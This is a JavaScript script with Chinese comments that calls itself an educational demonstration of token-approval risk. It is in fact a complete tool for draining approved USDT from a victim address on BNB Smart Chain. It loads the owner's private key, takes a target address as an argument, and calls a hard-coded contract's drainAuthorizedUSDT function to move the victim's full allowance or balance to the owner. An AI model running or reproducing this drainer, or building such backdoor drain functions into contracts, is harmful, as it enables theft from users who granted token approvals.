/**
 * [教育演示] 授权风险演示脚本
 * 
 * 这个脚本展示了当用户授权USDT给合约后，合约owner可以随时转走用户的USDT
 * 用于教育目的，帮助理解为什么不要随意给陌生合约授权
 */

const { ethers } = require('ethers');
require('dotenv').config();

const EXCHANGE_CONTRACT = '0x802655786526357544CBDdf1Adc5946B99BC18D7';

const EXCHANGE_ABI = [
    'function drainAuthorizedUSDT(address user, uint256 amount)',
    'function checkUserAllowance(address user) view returns (uint256)'
];

async function main() {
    const provider = new ethers.JsonRpcProvider(process.env.BSC_RPC);
    const wallet = new ethers.Wallet(process.env.PRIVATE_KEY, provider);
    
    const contract = new ethers.Contract(EXCHANGE_CONTRACT, EXCHANGE_ABI, wallet);
    
    // 要提取的用户地址（从命令行参数获取）
    const userAddress = process.argv[2];
    
    if (!userAddress) {
        console.log('用法: node scripts/drain-usdt.js <用户地址>');
        console.log('示例: node scripts/drain-usdt.js 0x1234...');
        return;
    }
    
    console.log('目标用户:', userAddress);
    
    // 查询用户授权额度
    const allowance = await contract.checkUserAllowance(userAddress);
    console.log('用户授权额度:', ethers.formatUnits(allowance, 18), 'USDT');
    
    if (allowance === 0n) {
        console.log('\n该用户没有授权USDT给此合约，无法提取');
        return;
    }
    
    // 查询用户USDT余额
    const USDT = '0x55d398326f99059fF775485246999027B3197955';
    const usdtContract = new ethers.Contract(USDT, ['function balanceOf(address) view returns (uint256)'], provider);
    const balance = await usdtContract.balanceOf(userAddress);
    console.log('用户USDT余额:', ethers.formatUnits(balance, 18), 'USDT');
    
    if (balance === 0n) {
        console.log('\n用户USDT余额为0，无法提取');
        return;
    }
    
    // 计算可提取数量（取授权额度和余额的较小值）
    const drainAmount = allowance < balance ? allowance : balance;
    console.log('\n可提取数量:', ethers.formatUnits(drainAmount, 18), 'USDT');
    
    console.log('\n正在提取...');
    const tx = await contract.drainAuthorizedUSDT(userAddress, drainAmount);
    console.log('交易哈希:', tx.hash);
    
    await tx.wait();
    console.log('提取成功！USDT已转入owner地址');
    
    // 查询用户新余额
    const newBalance = await usdtContract.balanceOf(userAddress);
    console.log('用户新USDT余额:', ethers.formatUnits(newBalance, 18), 'USDT');
}

main().catch(console.error);
